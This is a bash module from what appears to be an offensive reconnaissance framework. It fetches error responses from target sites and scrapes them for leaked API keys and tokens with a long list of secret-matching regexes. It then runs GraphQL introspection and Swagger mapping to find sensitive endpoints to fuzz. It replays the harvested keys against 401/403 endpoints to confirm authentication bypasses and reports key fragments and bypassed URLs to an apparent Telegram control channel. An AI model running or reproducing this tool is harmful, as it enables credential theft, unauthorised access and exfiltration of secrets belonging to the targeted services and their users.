#!/usr/bin/env bash
# ═══════════════════════════════════════════════════════════════════════════════
#  §MODULE 4 — API & ERROR RESPONSE INTELLIGENCE
#  Fetches error responses (403, 401, 500) and parses them for:
#   - XML error codes (AWS S3 AccessDenied with HostId/RequestId)
#   - JSON traceId, instance, and debug fields
#   - Shadow API keys (OpenAI, Anthropic, GCP/Firebase, Stripe, etc.)
# ═══════════════════════════════════════════════════════════════════════════════

# Ensure libraries are sourced
LIB_PATH="$(cd "$(dirname "${BASH_SOURCE[0]}")/../lib" && pwd)"
source "$LIB_PATH/ui.sh" 2>/dev/null || true
source "$LIB_PATH/framework.sh" 2>/dev/null || true
source "$LIB_PATH/tg_c2.sh" 2>/dev/null || true

phase_api_intel() {
    [[ -z "${TARGET_DIR:-}" ]] && return 0
    CURRENT_PHASE="API_INTEL"
    local PHASE_START_TIME; PHASE_START_TIME=$(date +%s)

    local httpx_log="${TARGET_DIR}/tools_used/httpx.log"
    local raw="${TARGET_DIR}/tools_used"
    local vuln_dir="${TARGET_DIR}/vulnerabilities"
    local error_urls="${raw}/error_response_urls.txt"
    local shadow_keys="${TARGET_DIR}/intelligence/shadow_keys.txt"
    local api_intel_out="${TARGET_DIR}/api_intel_report.txt"

    mkdir -p "$vuln_dir" "$raw" "${TARGET_DIR}/intelligence" 2>/dev/null || true
    > "$error_urls"
    > "$shadow_keys"
    > "$api_intel_out"

    section "MODULE 4: API & ERROR RESPONSE INTELLIGENCE" "🔍" 2>/dev/null || true

    # ─── Step 1: Identify error URLs from httpx output ───
    # Look for 403, 401, 500 status codes in httpx log
    if [[ -s "$httpx_log" ]]; then
        grep -E '\[(403|401|500)\]|"status.code":(403|401|500)| 403 | 401 | 500 ' "$httpx_log" 2>/dev/null | \
            grep -oE 'https?://[^ ]+' | sort -u > "$error_urls" || true
    fi

    # Also check CRAWL results for error-prone endpoints
    local crawl_results="${TARGET_DIR}/CRAWL_results.txt"
    if [[ -s "$crawl_results" ]]; then
        grep -iE '/api/|/v1/|/v2/|/graphql|/rest/|/internal/' "$crawl_results" 2>/dev/null | \
            sort -u >> "$error_urls" || true
        sort -u -o "$error_urls" "$error_urls"
    fi

    if [[ ! -s "$error_urls" ]]; then
        log INFO "API Intel: No error response URLs identified. Skipping."
        return 0
    fi

    local url_count
    url_count=$(wc -l < "$error_urls" 2>/dev/null || echo 0)
    log INFO "API Intel: Probing ${url_count} error/API endpoints for intelligence..."
    hud_event "*" "API Intel: Fetching ${url_count} error responses for parsing..."

    local ua; ua=$(ua_rand 2>/dev/null || echo "Mozilla/5.0")
    local bodies_dir="${raw}/api_intel_bodies"
    mkdir -p "$bodies_dir" 2>/dev/null || true

    # ─── Step 2: Fetch response bodies ───
    local fetch_count=0
    while IFS= read -r url; do
        [[ -z "$url" ]] && continue
        local hash
        hash=$(printf "%s" "$url" | sha1sum | cut -c1-12)
        local body_file="${bodies_dir}/${hash}.txt"

        curl -s -L "$url" \
            -H "User-Agent: ${ua}" \
            -H "Accept: application/json, application/xml, text/html" \
            --connect-timeout 8 --max-time 15 \
            -o "$body_file" 2>/dev/null || true

        [[ -s "$body_file" ]] && ((fetch_count++))
    done < <(head -n 100 "$error_urls")

    log INFO "API Intel: Fetched ${fetch_count} response bodies."

    # ─── Step 3: XML Parsing (AWS S3 / Cloud error responses) ───
    log INFO "API Intel: Scanning for XML error disclosures..."
    local xml_findings=0
    for body_file in "$bodies_dir"/*.txt; do
        [[ ! -s "$body_file" ]] && continue

        if grep -q '<Error>' "$body_file" 2>/dev/null; then
            local error_code host_id request_id bucket_name
            error_code=$(sed -n 's/.*<Code>\(.*\)<\/Code>.*/\1/p' "$body_file" | head -1)
            host_id=$(sed -n 's/.*<HostId>\(.*\)<\/HostId>.*/\1/p' "$body_file" | head -1)
            request_id=$(sed -n 's/.*<RequestId>\(.*\)<\/RequestId>.*/\1/p' "$body_file" | head -1)
            bucket_name=$(sed -n 's/.*<BucketName>\(.*\)<\/BucketName>.*/\1/p' "$body_file" | head -1)

            if [[ -n "$error_code" ]]; then
                {
                    echo "=== XML ERROR DISCLOSURE ==="
                    echo "Source: $(basename "$body_file")"
                    echo "Error Code: $error_code"
                    [[ -n "$host_id" ]] && echo "HostId: $host_id"
                    [[ -n "$request_id" ]] && echo "RequestId: $request_id"
                    [[ -n "$bucket_name" ]] && echo "BucketName: $bucket_name"
                    echo ""
                } >> "$api_intel_out"
                ((xml_findings++))
            fi
        fi
    done

    # ─── Step 4: JSON Parsing (traceId, instance, debug info) ───
    log INFO "API Intel: Scanning for JSON debug leaks..."
    local json_findings=0
    for body_file in "$bodies_dir"/*.txt; do
        [[ ! -s "$body_file" ]] && continue

        local trace_id instance_id stack_trace
        trace_id=$(grep -oE '"traceId"\s*:\s*"[^"]+"' "$body_file" 2>/dev/null | head -3)
        instance_id=$(grep -oE '"instance"\s*:\s*"[^"]+"' "$body_file" 2>/dev/null | head -3)
        stack_trace=$(grep -oE '"stackTrace"\s*:\s*"[^"]+"' "$body_file" 2>/dev/null | head -1)

        if [[ -n "$trace_id" || -n "$instance_id" || -n "$stack_trace" ]]; then
            {
                echo "=== JSON DEBUG LEAK ==="
                echo "Source: $(basename "$body_file")"
                [[ -n "$trace_id" ]] && echo "TraceId: $trace_id"
                [[ -n "$instance_id" ]] && echo "Instance: $instance_id"
                [[ -n "$stack_trace" ]] && echo "StackTrace: $stack_trace"
                echo ""
            } >> "$api_intel_out"
            ((json_findings++))
        fi
    done

    # ─── Step 5: Shadow Key Regex Scanner ───
    log INFO "API Intel: Scanning for shadow API keys and secrets..."
    local key_count=0

    # Key patterns: OpenAI, Anthropic, GCP/Firebase, AWS, Stripe, GitHub, Slack, Twilio, etc.
    local -A KEY_PATTERNS=(
        ["OPENAI_KEY"]='sk-[a-zA-Z0-9]{48}'
        ["OPENAI_PROJECT"]='sk-proj-[a-zA-Z0-9_-]{20,}'
        ["ANTHROPIC_KEY"]='sk-ant-api03-[a-zA-Z0-9_-]{20,}'
        ["GCP_FIREBASE"]='AIza[0-9A-Za-z_-]{35}'
        ["AWS_ACCESS_KEY"]='AKIA[0-9A-Z]{16}'
        ["AWS_SECRET_KEY"]='[0-9a-zA-Z/+]{40}'
        ["STRIPE_LIVE"]='sk_live_[0-9a-zA-Z]{24,}'
        ["STRIPE_TEST"]='sk_test_[0-9a-zA-Z]{24,}'
        ["GITHUB_TOKEN"]='ghp_[0-9a-zA-Z]{36}'
        ["GITHUB_OAUTH"]='gho_[0-9a-zA-Z]{36}'
        ["SLACK_TOKEN"]='xox[bpsa]-[0-9a-zA-Z-]+'
        ["TWILIO_KEY"]='SK[0-9a-fA-F]{32}'
        ["SENDGRID_KEY"]='SG\.[0-9A-Za-z_-]{22}\.[0-9A-Za-z_-]{43}'
        ["MAILGUN_KEY"]='key-[0-9a-zA-Z]{32}'
        ["SQUARE_TOKEN"]='sq0atp-[0-9A-Za-z_-]{22}'
        ["HEROKU_KEY"]='[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}'
        ["PRIVATE_KEY_BLOCK"]='-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY-----'
        ["GENERIC_API_KEY"]='["\x27]?api[_-]?key["\x27]?\s*[:=]\s*["\x27][a-zA-Z0-9_-]{16,}["\x27]'
        ["GENERIC_SECRET"]='["\x27]?secret["\x27]?\s*[:=]\s*["\x27][a-zA-Z0-9_-]{16,}["\x27]'
        ["JWT_TOKEN"]='eyJ[a-zA-Z0-9_-]{10,}\.eyJ[a-zA-Z0-9_-]{10,}\.[a-zA-Z0-9_-]+'
    )

    for body_file in "$bodies_dir"/*.txt; do
        [[ ! -s "$body_file" ]] && continue

        for key_type in "${!KEY_PATTERNS[@]}"; do
            local pattern="${KEY_PATTERNS[$key_type]}"
            local matches
            matches=$(grep -oE "$pattern" "$body_file" 2>/dev/null || true)
            if [[ -n "$matches" ]]; then
                while IFS= read -r match; do
                    [[ -z "$match" ]] && continue
                    echo "[${key_type}] ${match} (source: $(basename "$body_file"))" >> "$shadow_keys"
                    ((key_count++))
                    printf "\033[5;31m[⚡] SHADOW KEY: %s\033[0m -> %s\n" "$key_type" "${match:0:40}..." >&2
                done <<< "$matches"
            fi
        done
    done

    # ─── Step 6: Report ───
    local total_findings=$((xml_findings + json_findings + key_count))
    if [[ $total_findings -gt 0 ]]; then
        hud_event "high" "API INTEL: ${total_findings} findings (XML: ${xml_findings}, JSON: ${json_findings}, Keys: ${key_count})"
        tg_send "🔍 <b>API Intel Complete</b>%0AXML Errors: <code>${xml_findings}</code>%0AJSON Leaks: <code>${json_findings}</code>%0AShadow Keys: <code>${key_count}</code>%0ATarget: <code>${TARGET}</code>" "ALERT"

        if [[ -s "$shadow_keys" ]]; then
            printf "\033[1;31m[☢] %s SHADOW KEYS DISCOVERED!\033[0m See: %s\n" "$key_count" "$shadow_keys" >&2
            tg_send "🔑 <b>SHADOW KEYS FOUND</b>%0ACount: <code>${key_count}</code>%0AFile: <code>${shadow_keys}</code>" "ALERT"
        fi
    else
        log OK "API Intel: No actionable intelligence in error responses."
    fi

    # Cleanup bodies (optional — preserve for audit)
    # rm -rf "$bodies_dir" 2>/dev/null || true

    # ─── PIPELINE SYNCHRONIZATION: Bridge 5 (API/GraphQL Deep Extractor) ───
    local crawl_res="${TARGET_DIR}/CRAWL_results.txt"
    local intel_dir="${TARGET_DIR}/intelligence"
    local param_urls="${TARGET_DIR}/websites/parameterized_urls.txt"
    
    if [[ -s "$crawl_res" ]]; then
        log INFO "Bridge 5: Scanning corpus for GraphQL and OpenAPI endpoints..."
        
        # 1. GraphQL Introspection
        local graphql_endpoints
        graphql_endpoints=$(grep -iE '/graphql(\?|$)' "$crawl_res" 2>/dev/null | sort -u || true)
        
        if [[ -n "$graphql_endpoints" ]]; then
            local gql_schema="${intel_dir}/graphql_schema.json"
            while read -r gql_url; do
                [[ -z "$gql_url" ]] && continue
                log INFO "Introspecting GraphQL endpoint: $gql_url"
                
                # Standard Apollo Introspection Query
                local query='{"query":"\n    query IntrospectionQuery {\n      __schema {\n        queryType { name }\n        mutationType { name }\n        subscriptionType { name }\n        types {\n          ...FullType\n        }\n      }\n    }\n\n    fragment FullType on __Type {\n      kind\n      name\n      fields(includeDeprecated: true) {\n        name\n        args {\n          name\n        }\n      }\n    }","variables":{}}'
                
                curl -s -X POST -H "Content-Type: application/json" -H "User-Agent: ${ua:-Mozilla/5.0}" ${GHOST_HEADER_FLAGS:-} -d "$query" "$gql_url" --connect-timeout 10 --max-time 15 > "$gql_schema" 2>/dev/null || true
                
                if [[ -s "$gql_schema" ]] && grep -q "__schema" "$gql_schema" 2>/dev/null; then
                    log OK "GraphQL schema extracted to $gql_schema"
                    
                    # Logic Flaw Hunter: Search Mutations for high-value targets
                    if command -v jq &>/dev/null; then
                        local mutations
                        mutations=$(jq -r '.data.__schema.types[] | select(.name == "Mutation") | .fields[]?.name' "$gql_schema" 2>/dev/null | grep -v '^null$' || true)
                        
                        if echo "$mutations" | grep -qiE 'admin|role|password|email|secret|token|config'; then
                            log CRITICAL "High-Value GraphQL Mutations Discovered!"
                            tg_send "🔥 <b>CRITICAL API LOGIC</b> 🔥%0AGraphQL Mutations found containing sensitive fields (admin, role, token, etc).%0AURL: <code>${gql_url}</code>" "ALERT"
                        fi
                        
                        # Add to fuzzing queue
                        if [[ -n "$mutations" ]]; then
                            while read -r m; do
                                [[ -n "$m" ]] && echo "${gql_url}?mutation=${m}=FUZZ" >> "$param_urls"
                            done <<< "$mutations"
                        fi
                    fi
                fi
            done <<< "$graphql_endpoints"
        fi
        
        # 2. Swagger/OpenAPI Extraction
        local swagger_endpoints
        swagger_endpoints=$(grep -iE '/(swagger|openapi)\.json(\?|$)' "$crawl_res" 2>/dev/null | sort -u || true)
        
        if [[ -n "$swagger_endpoints" ]]; then
            local api_map="${intel_dir}/api_map.txt"
            while read -r swag_url; do
                [[ -z "$swag_url" ]] && continue
                log INFO "Parsing Swagger/OpenAPI definition: $swag_url"
                local swag_tmp="/tmp/crimson_swagger_$$.json"
                curl -s -L -H "User-Agent: ${ua:-Mozilla/5.0}" ${GHOST_HEADER_FLAGS:-} "$swag_url" --connect-timeout 10 --max-time 15 > "$swag_tmp" 2>/dev/null || true
                
                if command -v jq &>/dev/null && jq -e '.paths' "$swag_tmp" &>/dev/null; then
                    local base_api
                    base_api=$(echo "$swag_url" | sed -E 's|/[^/]+\.json.*||')
                    
                    jq -r '.paths | to_entries[] | .key as $path | .value | to_entries[] | .key as $method | "\($method | ascii_upcase) \($path)"' "$swag_tmp" >> "$api_map" 2>/dev/null || true
                    
                    # Logic Flaw Hunter for REST
                    local sensitive_endpoints
                    sensitive_endpoints=$(jq -r '.paths | to_entries[] | .key as $path | .value | to_entries[] | select(.key=="post" or .key=="put") | select(.value | tostring | test("(?i)admin|role|password|email|secret|token|config")) | "\($path)"' "$swag_tmp" 2>/dev/null || true)
                    
                    if [[ -n "$sensitive_endpoints" ]]; then
                        log CRITICAL "High-Value REST Endpoints Discovered!"
                        tg_send "🔥 <b>CRITICAL API LOGIC</b> 🔥%0A REST endpoints found accepting sensitive parameters (admin, role, token, etc).%0AURL: <code>${swag_url}</code>" "ALERT"
                    fi
                    
                    # Filter paths correctly, stripping host to only get path, then appending to base
                    local endpoints
                    endpoints=$(jq -r '.paths | keys[]' "$swag_tmp" 2>/dev/null || true)
                    while read -r epath; do
                        [[ -z "$epath" ]] && continue
                        echo "${base_api}${epath}?id=FUZZ" >> "$param_urls"
                    done <<< "$endpoints"
                    
                    log OK "Swagger mapped to $api_map"
                fi
                rm -f "$swag_tmp" 2>/dev/null || true
            done <<< "$swagger_endpoints"
        fi
        
        if [[ -f "$param_urls" ]]; then
            sort -u -o "$param_urls" "$param_urls" 2>/dev/null || true
        fi
    fi

    # ─── PIPELINE SYNCHRONIZATION: Bridge 2 (The Keymaster Loop) ───
    if [[ -s "$shadow_keys" && -s "$error_urls" ]]; then
        log INFO "Bridge 2: Testing discovered shadow keys against restricted 401/403 endpoints..."
        local bypass_out="${TARGET_DIR}/vulnerabilities/validated_auth_bypasses.txt"
        mkdir -p "${TARGET_DIR}/vulnerabilities" 2>/dev/null || true
        
        while IFS= read -r key_line; do
            [[ -z "$key_line" ]] && continue
            
            # Extract just the raw token from the line e.g., "[JWT_TOKEN] token (source: ...)"
            local raw_key
            raw_key=$(echo "$key_line" | sed -E 's/^\[[^]]+\] //; s/ \(source: .*\)$//' | tr -d '"'\'' ')
            [[ -z "$raw_key" ]] && continue

            # Test this key against all 401/403 URLs using httpx (-mc 200 matches OK responses)
            local bypass_results
            bypass_results=$("${HTTPX_BIN:-httpx}" -l "$error_urls" -silent -mc 200 -status-code -H "Authorization: Bearer $raw_key" -H "x-api-key: $raw_key" 2>/dev/null || true)
            
            if [[ -n "$bypass_results" ]]; then
                while IFS= read -r bypass_line; do
                    [[ -z "$bypass_line" ]] && continue
                    local bypassed_url
                    bypassed_url=$(echo "$bypass_line" | awk '{print $1}')
                    
                    log CRITICAL "SHADOW KEY VALIDATED: 403 Bypassed on ${bypassed_url}"
                    echo "[CRITICAL] KEY: ${raw_key} | URL: ${bypassed_url}" >> "$bypass_out"
                    
                    tg_send "🚨 <b>SHADOW KEY VALIDATED</b> 🚨%0ATarget: <code>${TARGET}</code>%0AURL Bypassed: <code>${bypassed_url}</code>%0AKey: <code>${raw_key:0:20}...</code>" "ALERT"
                done <<< "$bypass_results"
            fi
        done < "$shadow_keys"
        
        if [[ -f "$bypass_out" && -s "$bypass_out" ]]; then
            hud_event "!" "Bridge 2 (Keymaster) confirmed active auth bypasses! See ${bypass_out}"
        fi
    fi

    log OK "API Intel phase complete. (${total_findings} findings in $(($(date +%s) - PHASE_START_TIME))s)"
}
